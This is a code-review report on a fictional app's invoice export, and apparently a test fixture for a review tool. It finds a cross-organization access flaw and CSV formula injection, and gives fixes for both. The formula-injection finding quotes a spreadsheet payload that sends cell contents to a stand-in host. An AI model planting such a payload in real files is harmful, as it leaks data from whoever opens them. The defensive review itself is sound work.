---
mode: review
topic: invoice-export
verdict: CHANGES NEEDED
injection: no
---

<!-- A realistic change review of the fictional Lantern app. tests/finalize.sh uses it as the passing case. -->

## At a glance

Any admin or billing manager can download **another organization's** invoices by changing the org ID in the URL. Fix that before merging. The CSV formula issue is smaller but easy to fix.

## What you need to do

1. Check that the org in the URL is the caller's org in `exportInvoices`, or take the org from the login token only. Done when: the test `export rejects another org's id` fails before your fix and passes after.
2. Stop CSV cells that start with `=`, `+`, `-` or `@` from running as formulas, by prefixing them with a single quote in `cell`. Done when: a test exporting an invoice named `=HYPERLINK("x")` shows the cell as text.

## Findings

### F1. Cross-organization invoice export

The route checks the caller's role but not which organization the caller belongs to. This is an insecure direct object reference: the server trusts an ID that the user can change.

Rating: Impact 3 × Likelihood 2 = 6 (High)
Reason: Impact 3 because every customer's invoices, with names and amounts, are exposed; Likelihood 2 because any logged-in admin or billing manager can change the ID and org IDs are sequential; would drop to Medium if org IDs were random and never shown.
Where: api/invoices/export.ts:39 (the org ID comes from the URL and reaches the query at api/invoices/export.ts:45 with no check)
Proof: `const orgId = req.params.orgId;`
Searched: `user.orgId`, `orgId ===` in `api` → no match
Why it matters: one customer could download every other customer's invoices.
Fix: take the org from the login token, or compare `req.params.orgId` with `req.user.orgId` and return 404 when they differ. Better still, add a query helper that always scopes by the caller's org, so the check cannot be forgotten next time.
You do: check the export logs for exports where the org in the URL differs from the caller's org, and tell the security team if you find any.
Done when: the test `export rejects another org's id` fails before the fix and passes after.

### F2. CSV formula injection

Invoice fields are written into the CSV as they are. A spreadsheet treats a cell that starts with `=`, `+`, `-` or `@` as a formula.

Rating: Impact 2 × Likelihood 2 = 4 (Medium)
Reason: Impact 2 because a formula can mislead the person who opens the file or send cell contents to another site; Likelihood 2 because customer names are free text set by logged-in users; would drop to Low if names were limited to letters and digits.
Where: api/invoices/csv.ts:19
Proof: `return quote(text);`
Why it matters: a customer-controlled name such as `=HYPERLINK("https://example.test/?d="&A1)` runs when someone opens the export in a spreadsheet.
Fix: in `cell`, prefix any value that starts with `=`, `+`, `-` or `@` with a single quote before quoting it.
Done when: a test exporting an invoice named `=HYPERLINK("x")` shows the cell as text.

## Checked and cleared

- `db/migrations/0042_export_jobs.sql`: the new table stores IDs, a timestamp and a row count; no sensitive columns.
- `api/middleware/roles.ts`: the role check at api/middleware/roles.ts:7 is unchanged and only decides the role, not the org.
- Date range input in `api/invoices/export.ts`: parsed by `parseDateRange`, which rejects anything but YYYY-MM-DD (api/lib/dates.ts:12) and caps the range (api/lib/dates.ts:18).

## Assumptions

- Your answers: "1: billing managers may export." then "2: the export runs on the public API, behind no VPN."
- Billing managers may export: you said so, and the route allows them at api/invoices/export.ts:26.
- The code comment "org already checked upstream" (api/invoices/export.ts:38) is a claim to check; no upstream check was found.

## Sources read

- `api/invoices/export.ts`, `api/invoices/csv.ts`, `api/middleware/roles.ts` and `db/migrations/0042_export_jobs.sql` (the changed files)
- `api/lib/dates.ts` (called by the export route)
- Your answers
- Not read: none.
